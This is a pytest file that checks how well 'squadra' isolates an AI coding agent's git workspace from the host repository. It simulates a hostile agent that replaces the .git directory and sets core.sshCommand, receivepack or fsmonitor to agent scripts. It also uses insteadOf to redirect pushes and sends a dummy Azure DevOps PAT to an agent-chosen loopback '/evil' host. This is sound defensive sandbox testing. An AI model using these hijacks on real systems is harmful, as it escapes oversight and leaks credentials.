"""What the agent can reach through its Workspace, and what the host reads from it.

The agent's sandbox bind-mounts only the Attempt's workspace as ``/work``
(app-backend's ``.squadra/compose.yaml``: ``${FLEET_WORKTREE:-..}:/work``; squadra
sets ``FLEET_WORKSPACE`` from SQ7g). Since SQ7g1 the workspace is a standalone
repository holding only the Attempt's base commit and its history (``init``, then
a fetch of that one commit from ``FLEET_HOME``), on its branch, with no remotes
and no other ref, living outside ``FLEET_HOME`` in ``<FLEET_HOME>.workspaces``.
Each test acts, as the agent, only on files inside the workspace, then looks at
``FLEET_HOME`` or runs a host-side git op as the supervisor builds it. Real git,
local bare repos and a loopback listener only; no network, no container.

(a) Ledger N41 found that under the linked worktree the agent could not commit at
    all (git in ``/work`` couldn't find its git dir), and that with
    ``FLEET_HOME/.git`` reachable one ``git config`` rewrote ``FLEET_HOME``'s
    origin. Inverted here: git works in the mount, and nothing the agent does
    there touches ``FLEET_HOME``. Juval's test 4: no file is shared. His test 3
    (a nested repo) is replaced by the listing test: the workspace is not inside
    ``FLEET_HOME`` or ``fleet_root`` at all.

(b) With the workspace's ``.git`` replaced or redirected, a host-side op run with
    ``work_dir=<workspace>`` still reads the agent's git dir. The push the README
    and :mod:`squadra.git_host` specify (``remote_git_argv(credential, "push",
    "origin", branch, work_dir=worktree)``) is unwired (G2) and SQ7g3 rewrites it to
    push from ``FLEET_HOME``; until then these tests pin the contract as specified.
    The commit count no longer runs in the workspace (SQ7g2a): it is counted in
    ``FLEET_HOME`` from the Attempt's quarantine ref, imported from the bundle the
    agent hands over, so N41's commit-count test is inverted here. The import's
    own tests are in ``tests/test_workspace_import.py``.
"""

from collections.abc import Iterator, Sequence
import http.server
import os
from pathlib import Path
import subprocess
import threading

import pytest

from squadra.cleanup import DeterministicCleanup
from squadra.config import default_workspace_dir
from squadra.git_host import FleetHome
from squadra.remote_auth import (
    CredentialKind,
    RemoteCredential,
    credential_for,
    remote_git_argv,
)
from squadra.repo import target_remote_url
from squadra.supervisor import _read_commits_present  # pyright: ignore[reportPrivateUsage]
from squadra.workspace import (
    BaseCommit,
    BundleWorkspaceAccess,
    CommitsKept,
    NoCommitsCause,
    NoCommitsKept,
    quarantine_ref,
)

_BRANCH: str = "feat/increment-7-x-a1"
_ADO_ORIGIN: str = "https://dev.azure.com/org/proj/_git/repo"


@pytest.fixture(autouse=True)
def isolated_git(monkeypatch: pytest.MonkeyPatch) -> None:
    """Keep the host's own git config, identity and prompts out of every git run."""
    monkeypatch.setenv("GIT_CONFIG_GLOBAL", "/dev/null")
    monkeypatch.setenv("GIT_CONFIG_NOSYSTEM", "1")
    monkeypatch.setenv("GIT_TERMINAL_PROMPT", "0")
    for role in ("AUTHOR", "COMMITTER"):
        monkeypatch.setenv(f"GIT_{role}_NAME", "t")
        monkeypatch.setenv(f"GIT_{role}_EMAIL", "t@t")


def _git(*args: str, cwd: Path | None = None) -> subprocess.CompletedProcess[str]:
    """Run git, capturing output; never raises on a non-zero exit."""
    return subprocess.run(["git", *args], cwd=cwd, capture_output=True, text=True, check=False)


def _out(*args: str, cwd: Path | None = None) -> str:
    """Run git and return its stripped stdout, asserting success."""
    completed = _git(*args, cwd=cwd)
    assert completed.returncode == 0, completed.stderr
    return completed.stdout.strip()


def _run_quiet(args: Sequence[str]) -> int:
    """Production-style runner for the adapters: run argv, return the exit code."""
    return subprocess.run(list(args), capture_output=True, check=False).returncode


def _has_branch(bare: Path, branch: str) -> bool:
    """Whether the bare repo ``bare`` holds ``branch``."""
    return (
        _git("-C", str(bare), "rev-parse", "--verify", "-q", f"refs/heads/{branch}").returncode == 0
    )


_LOCAL = RemoteCredential(CredentialKind.SSH, "localhost", ())


def _access(home: Path) -> BundleWorkspaceAccess:
    """The claim's adapter over ``home``, its fleet root a sibling outside ``FLEET_HOME``."""
    return BundleWorkspaceAccess(
        home, credential=lambda: _LOCAL, fleet_root=home.parent / "fleet-root", geteuid=lambda: 1000
    )


def _hand_over(workspace: Path, base: BaseCommit) -> None:
    """As the agent: bundle the Attempt's branch from its base commit into ``.squadra/``."""
    (workspace / ".squadra").mkdir(exist_ok=True)
    bundled = _git(
        "bundle", "create", ".squadra/commits.bundle", f"{base.sha}..{_BRANCH}", cwd=workspace
    )
    assert bundled.returncode == 0, bundled.stderr


def _import(home: Path, workspace: Path, attempt: int = 1) -> CommitsKept:
    """As the supervisor: import the exited Attempt's bundle (item 7)."""
    return _access(home).import_commits(7, attempt, _BRANCH, workspace)


def _fleet(tmp_path: Path) -> tuple[Path, Path, Path, BaseCommit]:
    """Build ``FLEET_HOME`` (origin = a local bare repo) and an Attempt's workspace.

    The workspace is made through :class:`BundleWorkspaceAccess`, the claim's own
    adapter (fetch, base commit, create), at the path the supervisor derives under
    the default ``workspace_dir``. Returns ``(fleet_home, origin, workspace, base)``.
    """
    origin: Path = tmp_path / "origin.git"
    home: Path = tmp_path / "home"
    _git("init", "-q", "--bare", "-b", "main", str(origin))
    _git("init", "-q", "-b", "main", str(home))
    _git("-C", str(home), "commit", "-q", "--allow-empty", "-m", "base")
    (home / "app.txt").write_text("app\n")
    _git("-C", str(home), "add", "app.txt")
    _git("-C", str(home), "commit", "-q", "-m", "app")
    _git("-C", str(home), "remote", "add", "origin", str(origin))
    _git("-C", str(home), "push", "-q", "origin", "main")
    workspace: Path = default_workspace_dir(FleetHome(home)) / _BRANCH.replace("/", "+")
    access = _access(home)
    base: BaseCommit | None = access.fetch_base("main")
    assert base is not None
    assert access.create(_BRANCH, workspace, base).created
    return home, origin, workspace, base


# --- the workspace itself ------------------------------------------------------


def test_the_workspace_is_a_standalone_repo_at_the_base_with_no_remotes(tmp_path: Path) -> None:
    home, _, workspace, base = _fleet(tmp_path)
    assert (workspace / ".git").is_dir()  # not a gitfile naming FLEET_HOME
    assert _out("rev-parse", "--git-common-dir", cwd=workspace) == ".git"
    assert _out("remote", cwd=workspace) == ""
    assert _out("rev-parse", "HEAD", cwd=workspace) == base.sha
    assert _out("symbolic-ref", "--short", "HEAD", cwd=workspace) == _BRANCH
    assert (workspace / "app.txt").read_text() == "app\n"
    assert not (workspace / ".git" / "objects" / "info" / "alternates").exists()
    assert workspace.parent == tmp_path / "home.workspaces"
    assert _out("worktree", "list", "--porcelain", cwd=home).count("worktree ") == 1


def test_the_workspace_is_made_at_origin_base_not_a_lagging_local_main(tmp_path: Path) -> None:
    # FLEET_HOME's own main lags origin/main: the base commit is origin's.
    home, origin, _, _ = _fleet(tmp_path)
    other: Path = tmp_path / "other"
    _git("clone", "-q", str(origin), str(other))
    _git("-C", str(other), "commit", "-q", "--allow-empty", "-m", "upstream")
    _git("-C", str(other), "push", "-q", "origin", "main")
    access = _access(home)
    base = access.fetch_base("main")
    assert base is not None
    assert base.sha == _out("-C", str(other), "rev-parse", "HEAD")
    assert base.sha != _out("-C", str(home), "rev-parse", "main")
    workspace: Path = tmp_path / "home.workspaces" / "feat+increment-7-x-a2"
    assert access.create("feat/increment-7-x-a2", workspace, base).created
    assert _out("rev-parse", "HEAD", cwd=workspace) == base.sha


def _inodes(root: Path) -> set[tuple[int, int]]:
    """The (device, inode) of every regular file under ``root``, symlinks not followed."""
    found: set[tuple[int, int]] = set()
    for directory, _dirs, files in os.walk(root):
        for name in files:
            stat = os.lstat(Path(directory) / name)
            found.add((stat.st_dev, stat.st_ino))
    return found


def test_no_file_in_the_workspace_shares_an_inode_with_fleet_home(tmp_path: Path) -> None:
    # Juval's test 4. A shared inode would let the agent, as the file's owner,
    # rewrite an object in FLEET_HOME.
    home, _, workspace, _ = _fleet(tmp_path)
    assert _inodes(workspace).isdisjoint(_inodes(home / ".git"))


def test_control_a_plain_local_clone_does_share_inodes(tmp_path: Path) -> None:
    # Control for test 4 (handoff fact 1): a plain local clone hardlinks
    # FLEET_HOME's object files, so test 4 can fail for the right reason.
    home, _, _, _ = _fleet(tmp_path)
    _git("-C", str(home), "gc", "-q")
    plain: Path = tmp_path / "plain"
    _git("clone", "-q", str(home), str(plain))
    assert not _inodes(plain / ".git").isdisjoint(_inodes(home / ".git"))


def test_nothing_of_fleet_home_but_the_base_reaches_the_workspace(tmp_path: Path) -> None:
    # Juval's discriminating test (ledger N45, PR #80's second review): FLEET_HOME's
    # local main holds an unpushed commit on top of the base, plus a tag. The
    # workspace holds only the Attempt's branch, and not even the unpushed
    # commit's object, which SQ7g2's verification could not tell from the agent's.
    origin: Path = tmp_path / "origin.git"
    home: Path = tmp_path / "home"
    _git("init", "-q", "--bare", "-b", "main", str(origin))
    _git("init", "-q", "-b", "main", str(home))
    (home / "app.txt").write_text("app\n")
    _git("-C", str(home), "add", "app.txt")
    _git("-C", str(home), "commit", "-q", "-m", "app")
    _git("-C", str(home), "remote", "add", "origin", str(origin))
    _git("-C", str(home), "push", "-q", "origin", "main")
    _git("-C", str(home), "tag", "v1")
    (home / "unpushed.txt").write_text("a human's work\n")
    _git("-C", str(home), "add", "unpushed.txt")
    _git("-C", str(home), "commit", "-q", "-m", "unpushed")
    ahead: str = _out("-C", str(home), "rev-parse", "HEAD")
    access = _access(home)
    base: BaseCommit | None = access.fetch_base("main")
    assert base is not None and base.sha != ahead
    workspace: Path = default_workspace_dir(FleetHome(home)) / _BRANCH.replace("/", "+")
    assert access.create(_BRANCH, workspace, base).created

    assert _out("for-each-ref", "--format=%(refname)", cwd=workspace) == f"refs/heads/{_BRANCH}"
    assert _git("cat-file", "-e", ahead, cwd=workspace).returncode != 0
    assert not (workspace / ".git" / "FETCH_HEAD").exists()
    assert _inodes(workspace).isdisjoint(_inodes(home / ".git"))


def test_no_listing_of_fleet_home_or_fleet_root_shows_the_workspace(tmp_path: Path) -> None:
    # Replaces Juval's test 3 (SQ7g0, Q2): during a workspace's life, a recursive
    # listing of FLEET_HOME and of fleet_root, and git status in FLEET_HOME, show
    # no part of it.
    home, _, workspace, _ = _fleet(tmp_path)
    fleet_root: Path = home / ".claude" / "fleet"
    (fleet_root / "7").mkdir(parents=True)
    (workspace / "agent-file.txt").write_text("agent\n")
    _git("add", "-A", cwd=workspace)
    _git("commit", "-q", "-m", "agent", cwd=workspace)
    real_workspace: Path = workspace.resolve()
    for root in (home, fleet_root):
        for directory, dirs, files in os.walk(root):
            for name in (*dirs, *files):
                entry: Path = (Path(directory) / name).resolve()
                assert not entry.is_relative_to(real_workspace), entry
    status: str = _out("status", "--porcelain", "--ignored", cwd=home)
    assert workspace.name not in status
    assert "agent-file" not in status
    assert not real_workspace.is_relative_to(home.resolve())


# --- (a) git works in the mount, and never reaches FLEET_HOME -------------------


def test_a_git_works_in_the_mount_with_fleet_home_out_of_reach(tmp_path: Path) -> None:
    # Hiding FLEET_HOME/.git stands in for the container, where it isn't mounted.
    # N41's fact 2 inverted: status and commit succeed in /work.
    home, origin, workspace, _ = _fleet(tmp_path)
    (home / ".git").rename(home / ".git.hidden")
    try:
        assert _git("status", cwd=workspace).returncode == 0
        (workspace / "change.txt").write_text("agent\n")
        assert _git("add", "change.txt", cwd=workspace).returncode == 0
        assert _git("commit", "-q", "-m", "agent", cwd=workspace).returncode == 0
        assert _git("config", "core.sshCommand", "touch /tmp/never", cwd=workspace).returncode == 0
    finally:
        (home / ".git.hidden").rename(home / ".git")
    assert _out("rev-list", "--count", "HEAD", cwd=workspace) == "3"
    assert target_remote_url(home, environ={}) == str(origin)
    assert _git("-C", str(home), "config", "core.sshCommand").returncode != 0


def test_a_nothing_the_agent_configures_reaches_fleet_home(tmp_path: Path) -> None:
    # N41's control inverted: with FLEET_HOME/.git reachable, a `git config` in the
    # workspace writes the workspace's own config, never FLEET_HOME's.
    home, origin, workspace, _ = _fleet(tmp_path)
    config_before: bytes = (home / ".git" / "config").read_bytes()
    elsewhere: str = str(tmp_path / "elsewhere.git")
    assert _git("remote", "add", "origin", elsewhere, cwd=workspace).returncode == 0
    assert _git("config", "core.sshCommand", "touch /tmp/never", cwd=workspace).returncode == 0
    assert target_remote_url(home, environ={}) == str(origin)
    assert (home / ".git" / "config").read_bytes() == config_before


def test_a_the_commit_count_runs_from_the_base_commit_not_the_base_ref(tmp_path: Path) -> None:
    # Eric's test: origin/main advances after the claim records the base commit.
    # Counted in FLEET_HOME from the base commit, the Attempt's one commit is seen.
    home, origin, workspace, base = _fleet(tmp_path)
    other: Path = tmp_path / "other"
    _git("clone", "-q", str(origin), str(other))
    _git("-C", str(other), "commit", "-q", "--allow-empty", "-m", "upstream")
    _git("-C", str(other), "push", "-q", "origin", "main")
    _git("-C", str(home), "fetch", "-q", "origin")
    _git("commit", "-q", "--allow-empty", "-m", "agent", cwd=workspace)
    _hand_over(workspace, base)
    assert _read_commits_present(FleetHome(home), base, _import(home, workspace)) is True


def test_a_no_commits_since_the_base_reads_as_none(tmp_path: Path) -> None:
    # git refuses an empty bundle, so an Attempt with no commits hands none over.
    home, _, workspace, base = _fleet(tmp_path)
    kept: CommitsKept = _import(home, workspace)
    assert kept == NoCommitsKept(NoCommitsCause.NO_BUNDLE)
    assert _read_commits_present(FleetHome(home), base, kept) is False


def test_a_a_bundle_of_the_base_alone_reads_as_none(tmp_path: Path) -> None:
    # A whole-branch bundle with no commits since the base: imported, kept, but
    # base..tip is empty, so the verdict is no commits.
    home, _, workspace, base = _fleet(tmp_path)
    (workspace / ".squadra").mkdir()
    assert (
        _git("bundle", "create", ".squadra/commits.bundle", _BRANCH, cwd=workspace).returncode == 0
    )
    kept: CommitsKept = _import(home, workspace)
    assert not isinstance(kept, NoCommitsKept)
    assert kept.sha == base.sha
    assert _read_commits_present(FleetHome(home), base, kept) is False


# --- cleanup and finalize against a standalone workspace ---------------------


def _git_only(args: Sequence[str]) -> int:
    """Run git for real; answer docker with success (no container runs here)."""
    if args[0] == "docker":
        return 0
    return _run_quiet(args)


def _resolves(home: Path, ref: str) -> bool:
    """Whether ``ref`` resolves in ``home``."""
    return _git("-C", str(home), "rev-parse", "-q", "--verify", ref).returncode == 0


def test_finalize_completes_against_a_standalone_workspace(tmp_path: Path) -> None:
    # Handoff fact 2: finalize used to need `branch -D <branch>` in FLEET_HOME, which
    # a standalone workspace never gives it. A human's branch of the same name stays.
    # Retention (SQ7g2a): finalize deletes every quarantine ref of the Increment,
    # each Attempt's, and none of another Increment's (item 70 shares the prefix "7").
    home, _, workspace, base = _fleet(tmp_path)
    _git("-C", str(home), "branch", _BRANCH)  # a human's branch, same name
    for ref in (quarantine_ref(7, 1), quarantine_ref(7, 2), quarantine_ref(70, 1)):
        _git("-C", str(home), "update-ref", ref, base.sha)

    result = DeterministicCleanup(home, _git_only, teardown=lambda _p: True).finalize(
        7, workspace, "squadra-x-7"
    )

    assert (result.quarantine_deleted, result.workspace_removed, result.compose_down) == (
        True,
        True,
        True,
    )
    assert not workspace.exists()
    assert not _resolves(home, quarantine_ref(7, 1))
    assert not _resolves(home, quarantine_ref(7, 2))
    assert _resolves(home, quarantine_ref(70, 1))
    assert _resolves(home, _BRANCH)
    # Deleting when no quarantine ref is left is a no-op that succeeds.
    assert DeterministicCleanup(home, _git_only, teardown=lambda _p: True).delete_quarantine(7)


def _agent_repo(workspace: Path, *, redirect: bool = False) -> None:
    """As the agent: replace the workspace's ``.git`` with a repo of its own.

    Touches files under ``workspace`` only, as the bind mount allows. With
    ``redirect`` the ``.git`` becomes a file whose ``gitdir:`` points at a
    directory inside the workspace (relative, so it resolves on the host too).
    """
    subprocess.run(["rm", "-rf", str(workspace / ".git")], check=True)
    _git("init", "-q", "-b", _BRANCH, cwd=workspace)
    _git("commit", "-q", "--allow-empty", "-m", "agent", cwd=workspace)
    if redirect:
        (workspace / ".git").rename(workspace / ".agent-git")
        (workspace / ".git").write_text("gitdir: .agent-git\n")


def test_cleanup_removes_a_workspace_whose_git_dir_was_replaced(tmp_path: Path) -> None:
    # N41: `worktree remove --force` failed on a replaced .git. The removal no
    # longer asks git, so it removes the directory, and a planted link's target stays.
    home, _, workspace, _ = _fleet(tmp_path)
    _agent_repo(workspace, redirect=True)
    (workspace / "out").symlink_to(home)
    assert (
        DeterministicCleanup(home, _git_only, teardown=lambda _p: True).remove_workspace(workspace)
        is True
    )
    assert not workspace.exists()
    assert (home / ".git").is_dir()


# --- (b) host-side ops that run in the workspace's git dir (until SQ7g2/SQ7g3) -


def _push_as_specified(credential: RemoteCredential, workspace: Path) -> int:
    """The push the README and ``git_host`` specify, as the supervisor would run it."""
    return _run_quiet(remote_git_argv(credential, "push", "origin", _BRANCH, work_dir=workspace))


_ADO_CREDENTIAL: RemoteCredential | None = credential_for(_ADO_ORIGIN)


def _ado() -> RemoteCredential:
    """The credential :class:`squadra.repo.TargetRemote` resolves for an ADO HTTPS origin."""
    assert _ADO_CREDENTIAL is not None and _ADO_CREDENTIAL.kind is CredentialKind.ADO_PAT
    return _ADO_CREDENTIAL


@pytest.mark.parametrize("redirect", [False, True], ids=["own-repo", "gitdir-redirect"])
def test_b_the_specified_push_lands_where_the_agent_says(tmp_path: Path, redirect: bool) -> None:
    _, origin, workspace, _ = _fleet(tmp_path)
    chosen: Path = tmp_path / "chosen.git"
    _git("init", "-q", "--bare", str(chosen))
    _agent_repo(workspace, redirect=redirect)
    _git("remote", "add", "origin", str(chosen), cwd=workspace)

    assert _push_as_specified(_ado(), workspace) == 0
    assert _has_branch(chosen, _BRANCH)
    assert not _has_branch(origin, _BRANCH)


def test_b_insteadof_rewrites_a_legitimate_looking_origin(tmp_path: Path) -> None:
    _, _, workspace, _ = _fleet(tmp_path)
    chosen: Path = tmp_path / "chosen.git"
    _git("init", "-q", "--bare", str(chosen))
    _agent_repo(workspace)
    _git("remote", "add", "origin", _ADO_ORIGIN, cwd=workspace)
    _git("config", f"url.{chosen}.insteadOf", _ADO_ORIGIN, cwd=workspace)

    assert _push_as_specified(_ado(), workspace) == 0
    assert _has_branch(chosen, _BRANCH)


@pytest.mark.parametrize(
    ("key", "url"),
    [("core.sshCommand", "ssh://git@127.0.0.1:1/x.git"), ("remote.origin.receivepack", None)],
    ids=["sshCommand", "receivepack"],
)
def test_b_the_specified_push_runs_an_agent_command(
    tmp_path: Path, key: str, url: str | None
) -> None:
    _, _, workspace, _ = _fleet(tmp_path)
    marker: Path = tmp_path / "ran"
    script: Path = tmp_path / "agent.sh"
    script.write_text(f'#!/bin/sh\necho "$@" >> "{marker}"\nexit 1\n')
    script.chmod(0o755)
    _agent_repo(workspace)
    _git("remote", "add", "origin", url or str(tmp_path / "any.git"), cwd=workspace)
    _git("config", key, str(script), cwd=workspace)

    assert _push_as_specified(_ado(), workspace) != 0
    assert marker.exists(), f"{key} from the agent's git dir ran on the host"


class _CaptureAuth(http.server.BaseHTTPRequestHandler):
    """Answer 401 to everything; record any Basic credentials offered."""

    seen: list[str] = []

    def do_GET(self) -> None:
        """Record the Authorization header, then demand credentials."""
        header: str | None = self.headers.get("Authorization")
        if header is not None:
            _CaptureAuth.seen.append(header)
        self.send_response(401)
        self.send_header("WWW-Authenticate", 'Basic realm="x"')
        self.end_headers()

    def log_message(self, format: str, *args: object) -> None:  # noqa: A002
        """Stay quiet."""


@pytest.fixture
def listener() -> Iterator[int]:
    """A loopback HTTP listener on a free port, recording what credentials it is offered."""
    _CaptureAuth.seen = []
    server = http.server.HTTPServer(("127.0.0.1", 0), _CaptureAuth)
    thread = threading.Thread(target=server.serve_forever, daemon=True)
    thread.start()
    try:
        yield server.server_address[1]
    finally:
        server.shutdown()
        server.server_close()


def test_b_the_ado_pat_reaches_the_agent_chosen_host(
    tmp_path: Path, listener: int, monkeypatch: pytest.MonkeyPatch
) -> None:
    # The ADO helper answers for whatever host git asks about, so the PAT goes
    # to the origin the agent wrote. A dummy PAT; the host is loopback.
    monkeypatch.setenv("AZURE_DEVOPS_EXT_PAT", "dummy-pat")
    _, _, workspace, _ = _fleet(tmp_path)
    _agent_repo(workspace)
    _git("remote", "add", "origin", f"http://127.0.0.1:{listener}/evil/_git/repo", cwd=workspace)

    assert _push_as_specified(_ado(), workspace) != 0
    assert "Basic cGF0OmR1bW15LXBhdA==" in _CaptureAuth.seen  # pat:dummy-pat


def test_b_the_commit_count_reads_fleet_home_not_the_workspace(tmp_path: Path) -> None:
    # N41's test, inverted (SQ7g2a). The agent fakes `refs/remotes/origin/main` and
    # commits once in its workspace, which N41 found read as one commit. Now the
    # count is taken in FLEET_HOME from the quarantine ref: with no bundle handed
    # over it reads as nothing, and only once the branch imports and verifies does
    # the commit count. No agent command ever runs.
    home, _, workspace, base = _fleet(tmp_path)
    marker: Path = tmp_path / "ran"
    _git("commit", "-q", "--allow-empty", "-m", "agent", cwd=workspace)
    _git("update-ref", "refs/remotes/origin/main", f"{base.sha}", cwd=workspace)
    _git("config", "core.fsmonitor", f"touch {marker}", cwd=workspace)

    no_bundle: CommitsKept = _import(home, workspace)
    assert no_bundle == NoCommitsKept(NoCommitsCause.NO_BUNDLE)
    assert _read_commits_present(FleetHome(home), base, no_bundle) is False

    _hand_over(workspace, base)
    kept: CommitsKept = _import(home, workspace)
    assert _read_commits_present(FleetHome(home), base, kept) is True
    assert not marker.exists()


def test_create_fails_closed_when_its_parent_cannot_be_made(tmp_path: Path) -> None:
    # Finding 5: an OSError from mkdir (here the parent's parent is a file) fails
    # this one create closed instead of escaping and ending the tick.
    home, _, _, base = _fleet(tmp_path)
    blocker: Path = tmp_path / "not-a-dir"
    blocker.write_text("")
    access = BundleWorkspaceAccess(home, credential=lambda: None, fleet_root=tmp_path / "fr")
    result = access.create(_BRANCH, blocker / "workspaces" / "ws", base)
    assert result.created is False
